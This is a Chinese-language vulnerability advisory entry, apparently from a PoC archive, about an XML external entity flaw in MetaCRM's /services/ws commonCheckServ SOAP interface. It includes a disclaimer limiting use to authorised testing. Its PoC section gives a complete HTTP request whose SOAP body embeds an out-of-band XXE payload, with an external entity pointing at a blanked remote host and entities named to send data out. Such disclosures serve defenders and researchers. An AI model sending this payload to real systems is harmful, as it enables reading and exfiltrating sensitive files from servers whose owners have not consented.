---
title: MetaCRM /services/ws commonCheckServ XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: ''
product: MetaCRM
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/01McgZgYh9tcHDIvAXJcSD51Hcva4okQKEI3UBryKuevNOP6UhVxzf2Fv19oUlgDxUGFdRZT-_VwKqDh4en9sqbpKRTwAblgRdvJJwJBhep3lkWYVqhqMZAk
references:
- https://mrxn.net/jswz/metasoft-services-ws-dom4j-xxe.html
---

# MetaCRM /services/ws commonCheckServ XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/01McgZgYh9tcHDIvAXJcSD51Hcva4okQKEI3UBryKuevNOP6UhVxzf2Fv19oUlgDxUGFdRZT-_VwKqDh4en9sqbpKRTwAblgRdvJJwJBhep3lkWYVqhqMZAk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：MetaCRM
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

MetaCRM 客户关系管理系统是一款用于企业客户关系管理的软件，提供客户信息管理、销售流程跟踪等功能。其/services/ws 接口存在 XML 外部实体注入漏洞，攻击者可以通过构造恶意的XML数据，利用外部实体注入（XXE）技术读取服务器上的敏感文件或执行其他未授权操作，可能导致敏感信息泄露。

## PoC

```http
POST /services/ws HTTP/1.1
Host: 
Content-Type: text/xml
Content-Length: 432
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36 skyeye-scanner

Accept-Encoding: gzip

<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="http://data.service.ws.metasoft.com/">
   <soap:Body>
      <tns:commonCheckServ>
         <accessSessionValue><![CDATA[<!DOCTYPE convert [ <!ENTITY % remote SYSTEM "http://">%remote;%int;%send;]>]]></accessSessionValue>
         <objectname>1</objectname>
         <recordid>1</recordid>
      </tns:commonCheckServ>
   </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2026/2026_metacrm-services-ws-commoncheckserv-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_metacrm-services-ws-commoncheckserv-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/metasoft-services-ws-dom4j-xxe.html
